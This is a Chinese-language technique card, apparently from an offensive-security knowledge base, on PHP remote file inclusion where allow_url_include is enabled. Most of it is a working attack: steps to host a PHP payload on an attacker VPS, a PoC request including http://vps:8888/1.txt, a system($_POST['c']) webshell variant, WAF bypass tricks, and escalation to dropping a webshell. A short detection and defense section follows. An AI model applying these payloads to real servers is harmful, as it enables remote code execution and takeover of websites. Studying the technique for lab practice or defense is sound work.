---
id: web-php-file-inclusion-rfi-http-include-rce
title: 远程文件包含 RFI：allow_url_include=On 时 include 远程 HTTP 文件直接执行 PHP 代码
type: scenario
domain: web
path: web/php/file-inclusion
technique: remote-file-inclusion-http-rce
aliases:
- RFI
- 远程文件包含
- allow_url_include 远程包含
- page=http://vps/shell.txt
- include 远程 URL
tags:
- php
- file-inclusion
- rfi
- allow-url-include
- rce
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V726
  verified_at: '2026-11-14T04:58:20+08:00'
  notes: 已对照原文与全部21张图核对：图5 显示 allow_url_fopen=On/allow_url_include=On；图6 page=http://<vps>/1.txt 回显 phpinfo；图8/11 远程图片马（同站与VPS）包含；图12 包含后 shell.php 落地。卡内依赖关系（allow_url_include 需 allow_url_fopen 同时开启）与 PHP 手册一致；PoC 与原 payload 等价（python2 SimpleHTTPServer→python3 http.server 属等价改写）。原文未显式标注受影响版本，仅 DVWA/PHP 7.3.4 环境，不设 affected_versions。未验证点：靶场未复跑
---

## 一句话结论

当 PHP 开启 `allow_url_include=On` 且 include 参数可控时，把参数换成 `http://vps/shell.txt` 这类远程 URL，PHP 会拉取远程内容并当作本地文件包含执行，攻击者无需上传点即可在目标上执行任意 PHP（弹 phpinfo、命令执行或写 webshell）。

## 原理

- PHP 的 `include`/`require` 在 `allow_url_include=On` 时接受 URL 形式的流包装器（`http://`、`ftp://` 等）；`http://` 包装器把远端响应体读成“文件内容”，再由 PHP 解析器按 PHP 代码执行。
- 与 LFI 的区别只在“文件在哪里”：远程包含时内容完全由攻击者控制，因此不需要目标上已有可执行文件、上传点或日志投毒；PHP 代码可放在任意文本文件里（不必 .php 后缀，因为是否执行只取决于 include 解析，不取决于 Web 服务器扩展名映射）。
- 依赖：`allow_url_include=On`（默认 Off，PHP 手册同时要求 `allow_url_fopen=On`，多数环境两者一起开）；如果仅 `allow_url_fopen=On` 而 `allow_url_include=Off`，`file_get_contents` 能取远程内容但 include 不会执行它。

## 触发条件

- 用户可控参数直接进入 `include`/`require`/`include_once`/`require_once`，且未做协议白名单（只挡 `../` 无效）。
- `allow_url_include=On`（部分版本还要求 `allow_url_fopen=On`）；目标能出网访问攻击者 VPS。
- 出网受限时可用 `data://` 内联作为等价的无文件变体（同样依赖 allow_url_include）。

## 利用步骤

1. 在 VPS 放置 `1.txt`，内容为 `<?php phpinfo();?>`（或 `<?php system($_POST['c']);?>`），目录下起 HTTP 服务（如 `python3 -m http.server 8888`）。
2. 先确认目标参数存在包含：`?page=index.php` 之类正常，`?page=/etc/passwd` 能读文件说明是 include。
3. 传远程 URL：`?page=http://vps:8888/1.txt`，观察 phpinfo 或命令回显；若被过滤，尝试 `http://` 大小写、`http:%2f%2f`、换行/空格拆分、短链接跳转等。
4. 拿到回显后改为功能性载荷（命令执行、写 webshell），注意远程文件内容不落地在目标磁盘，需按需先写马。
5. 若 `allow_url_include=Off`，改走日志包含、session 文件、上传图片马 + LFI、`php://filter` 链等落地型方案。

## PoC

```text
VPS: 1.txt 内容  <?php phpinfo();?>
VPS: python3 -m http.server 8888

GET /vulnerabilities/fi/?page=http://vps:8888/1.txt HTTP/1.1
Host: target

命令执行变体: 1.txt 内容 <?php system($_POST['c']);?>，POST c=id
```

## 变体与关联

- 变体：远程图片马（jpg 内嵌 PHP），同时绕过对 URL 后缀/内容的弱检查（如要求以图片结尾）。
- 变体：`data://text/plain,<?php ...?>` 内联代码，不依赖外网主机，但依赖 allow_url_include 且受 URL 长度限制。
- 变体：`ftp://` 等其他 URL 包装器，取决于目标允许的协议。
- 关联：[[web-php-file-inclusion-data-wrapper-short-tag-rce]]（同依赖 allow_url_include 的内联变体）、[[web-php-file-inclusion-access-log-poisoning-webshell]]（allow_url_include 关闭时的替代）。
- 边界：目标不能出网、DNS 解析被限制、WAF 拦截 `http://` 关键字、allow_url_include=Off 时不可用。

## 检测与防御

- 检测：include 参数出现 `http://`/`https://`/`ftp://`/`data://` 等 scheme；目标服务器向陌生主机发起 HTTP 请求；Web 进程异常外连。
- 防御：`allow_url_include=Off`（默认值，保持关闭）、`allow_url_fopen=Off`（按业务）；include 参数白名单映射、禁止用户输入直接拼接；出网最小化；WAF 拦截参数中的 URL 包装器关键字。
